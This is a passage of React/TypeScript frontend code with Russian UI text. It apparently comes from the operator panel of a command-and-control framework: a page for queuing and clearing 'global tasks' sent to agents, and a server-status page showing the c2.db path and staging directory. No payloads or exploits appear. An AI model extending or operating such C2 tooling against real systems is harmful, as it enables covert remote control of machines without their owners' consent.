      await postJSON('/api/global', { raw })
      notify('Global task добавлен', 'ok')
      await load()
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    }
  }

  const clear = async () => {
    if (!window.confirm('Очистить all global tasks?')) return
    try {
      await api('/api/global', { method: 'DELETE' })
      notify('Global tasks очищены', 'ok')
      await load()
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    }
  }

  return (
    <div className="grid two-panels">
      <section className="panel">
        <div className="panel-head"><h2>Добавить</h2></div>
        <textarea className="json-area" value={raw} onChange={(e) => setRaw(e.target.value)} spellCheck={false} />
        <div className="form-row">
          <button className="btn primary" onClick={() => void add()}>Добавить</button>
          <button className="btn danger" onClick={() => void clear()}>Очистить всё</button>
        </div>
      </section>
      <section className="panel">
        <div className="panel-head"><h2>Задачи</h2><span className="muted">{tasks.length}</span></div>
        {tasks.length === 0 ? <div className="empty">Нет global tasks</div> : (
          <div className="global-list">
            {tasks.map((t) => (
              <div className="global-item" key={t.ID}>
                <div className="muted small">#{t.ID} · {formatTime(t.Created)}</div>
                <pre className="terminal">{t.Payload}</pre>
              </div>
            ))}
          </div>
        )}
      </section>
    </div>
  )
}

interface ServerStatus {
  user: string
  db_path: string
  cwd: string
  stage_dir: string
  web_dir: string
}

function SettingsPage() {
  const [status, setStatus] = useState<ServerStatus | null>(null)
  const [error, setError] = useState('')

  useEffect(() => {
    api<ServerStatus>('/api/status')
      .then(setStatus)
      .catch((e) => setError(e instanceof Error ? e.message : String(e)))
  }, [])

  return (
    <section className="panel">
      <div className="panel-head">
        <h2>Статус сервера</h2>
        <span className="muted">откуда реально читается/пишется БД</span>
      </div>
      {error && <div className="form-error">{error}</div>}
      {!status ? (
        <div className="empty">Загрузка…</div>
      ) : (
        <div className="info-grid">
          <Info label="DB path" value={status.db_path} />
          <Info label="CWD" value={status.cwd} />
          <Info label="Stage dir" value={status.stage_dir} />
          <Info label="Web dir" value={status.web_dir} />
          <Info label="Operator" value={status.user} />
        </div>
      )}
      <p className="muted small">
        Если <code>DB path</code> указывает на старый <code>c2.db</code> (например,
        root-owned <code>server/c2.db</code>), агент будет виден как старый, а
        задачи будут падать с <code>readonly database</code>. Запусти сервер из
        <code>server/cmd</code> или задай <code>C2_DB=/path/to/c2.db</code>.
        При старте сервер теперь падает с явной ошибкой, если файл БД недоступен
        для записи.
      </p>
    </section>
  )
}
